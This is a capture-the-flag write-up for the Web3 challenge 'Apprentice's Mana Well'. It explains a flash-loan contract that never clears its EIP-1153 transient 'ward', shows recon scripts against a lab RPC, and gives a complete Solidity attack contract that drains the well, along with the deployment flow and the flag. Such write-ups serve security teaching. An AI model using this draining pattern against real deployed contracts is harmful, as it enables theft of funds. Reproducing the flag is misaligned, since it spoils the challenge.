# Apprentice's Mana Well (MCTF)

- **Category:** Blockchain / Web3
- **Target:** `nc 10.240.9.80 31337`, RPC `http://10.240.9.80:8545`
- **Flag:** `MCTF26{tr4ns13nt_w4rds_l1ng3r_d17ba4}`

## Summary

The Setup contract marks the challenge solved when the Mana Well balance is zero. The Well offers a flash loan that grants the caller a **transient ward** (EIP-1153 `TSTORE`/`TLOAD`) for the duration of the callback, then checks that `balance >= oldBalance + fee`. However, it never clears the transient ward after the flash loan returns. `withdraw()` skips balance deduction when `msg.sender` is the active ward, so in the same transaction we can flash-loan with zero fee, let the ward persist, and withdraw the entire well balance.

## Recon / commands run

### Instance info

```bash
printf 'info\n' | nc -w 5 10.240.9.80 31337
```

Output:

```text
id: Setup
rpc_port: 8545
chain_id: 31337
contract: 0xD509309c6ee274F1470927C24aF897f6D5D3dCA1
deployer: 0x5b5f3a8CF038Ec88416B614cB8677Be29E61c99e
```

### On-chain inspection

```python
python3 - <<'PY'
import requests
rpc='http://10.240.9.80:8545'
addr='0xD509309c6ee274F1470927C24aF897f6D5D3dCA1'
def rpc_call(method, params):
    r=requests.post(rpc,json={"jsonrpc":"2.0","id":1,"method":method,"params":params})
    return r.json()
print('code_len', len(rpc_call('eth_getCode',[addr,'latest'])['result']))
print('balance', rpc_call('eth_getBalance',[addr,'latest'])['result'])
PY
```

Setup contract selectors/behavior (from bytecode):
- `isSolved()` = `0x64d98f6e` → returns `balance(well) == 0`
- `well()` = `0xc0878f0c` → returns `0x3b718aa640cdae7a3672002b491b898885545af2`

### Well inspection

```python
python3 - <<'PY'
import requests
rpc='http://10.240.9.80:8545'
well='0x3b718aa640cdae7a3672002b491b898885545af2'
def c(m,p):
    return requests.post(rpc,json={"jsonrpc":"2.0","id":1,"method":m,"params":p}).json()['result']
print('bal', c('eth_getBalance',[well,'latest']))
code=c('eth_getCode',[well,'latest'])
print('code_len', len(code))
PY
```

Output:

```text
bal 0x8ac7230489e80000   # 10 ETH
code_len 5520
```

Function selectors (4byte.directory):

```bash
curl -sS "https://www.4byte.directory/api/v1/signatures/?hex_signature=0x5296a431"
# flashLoan(uint256,bytes)

curl -sS "https://www.4byte.directory/api/v1/signatures/?hex_signature=0xbf333f2c"
# FEE_BPS()
```

Also present: `withdraw(uint256)` `0x2e1a7d4d`, `balanceOf(address)` `0x70a08231`, `deposit()` `0xd0e30db0`.

## Vulnerability

Key observations from disassembly/trace:

- `flashLoan(uint256,bytes)`:
  - requires transient ward slot 0 is zero (`TLOAD`), else reverts `A ward is already active`
  - computes `fee = amount * 10 / 10000`
  - sets transient ward to `msg.sender` (`TSTORE`)
  - calls `msg.sender` with callback selector `0x678d3ed4(amount, fee, data)`; requires callee has code (`EXTCODESIZE` check)
  - requires `address(this).balance >= oldBalance + fee`
  - **does not clear the transient ward**
- `withdraw(uint256)`:
  - if `msg.sender != ward`, deducts `balances[msg.sender]`
  - if `msg.sender == ward`, skips balance deduction (ward privilege)
  - sends ETH to `msg.sender`
- `deposit()` / receive: deposit requires no active ward; plain receive accepts ETH without crediting balance.

Because transient storage persists for the entire transaction, after `flashLoan` returns the caller is still ward and can `withdraw` the full well balance with no accounting deduction.

## Exploit

The attack must be done from a contract (not constructor-only, because flashLoan requires callback target extcodesize > 0; also callback happens during constructor before code is deployed).

### Attack contract

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;
interface IWell {
    function flashLoan(uint256 amount, bytes calldata data) external;
    function withdraw(uint256 amount) external;
}
contract Attack {
    address owner;
    IWell well;
    constructor(address _well) { owner = msg.sender; well = IWell(_well); }
    function attack() external {
        well.flashLoan(0, "");                 // become transient ward, fee=0
        well.withdraw(address(well).balance);  // ward bypass: no balance deduction
        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok);
    }
    fallback() external payable {} // handles 0x678d3ed4 callback
    receive() external payable {}
}
```

### Compile, deploy, attack

Compiled with `py-solc-x` (solc 0.8.28), deployed/called with web3.py:

```python
# /tmp/opencode/doit3.py (core flow)
acct=Account.create()
# fund via nc: printf 'fund <addr> 1\n' | nc -w 5 10.240.9.80 31337
# deploy Attack(well), then call attack()
```

Observed result:

```text
deploy 1
attack 1
well bal 0
solved True
```

### Flag

```bash
printf 'flag\n' | nc -w 5 10.240.9.80 31337
```

Output:

```text
| MCTF26{tr4ns13nt_w4rds_l1ng3r_d17ba4} |
```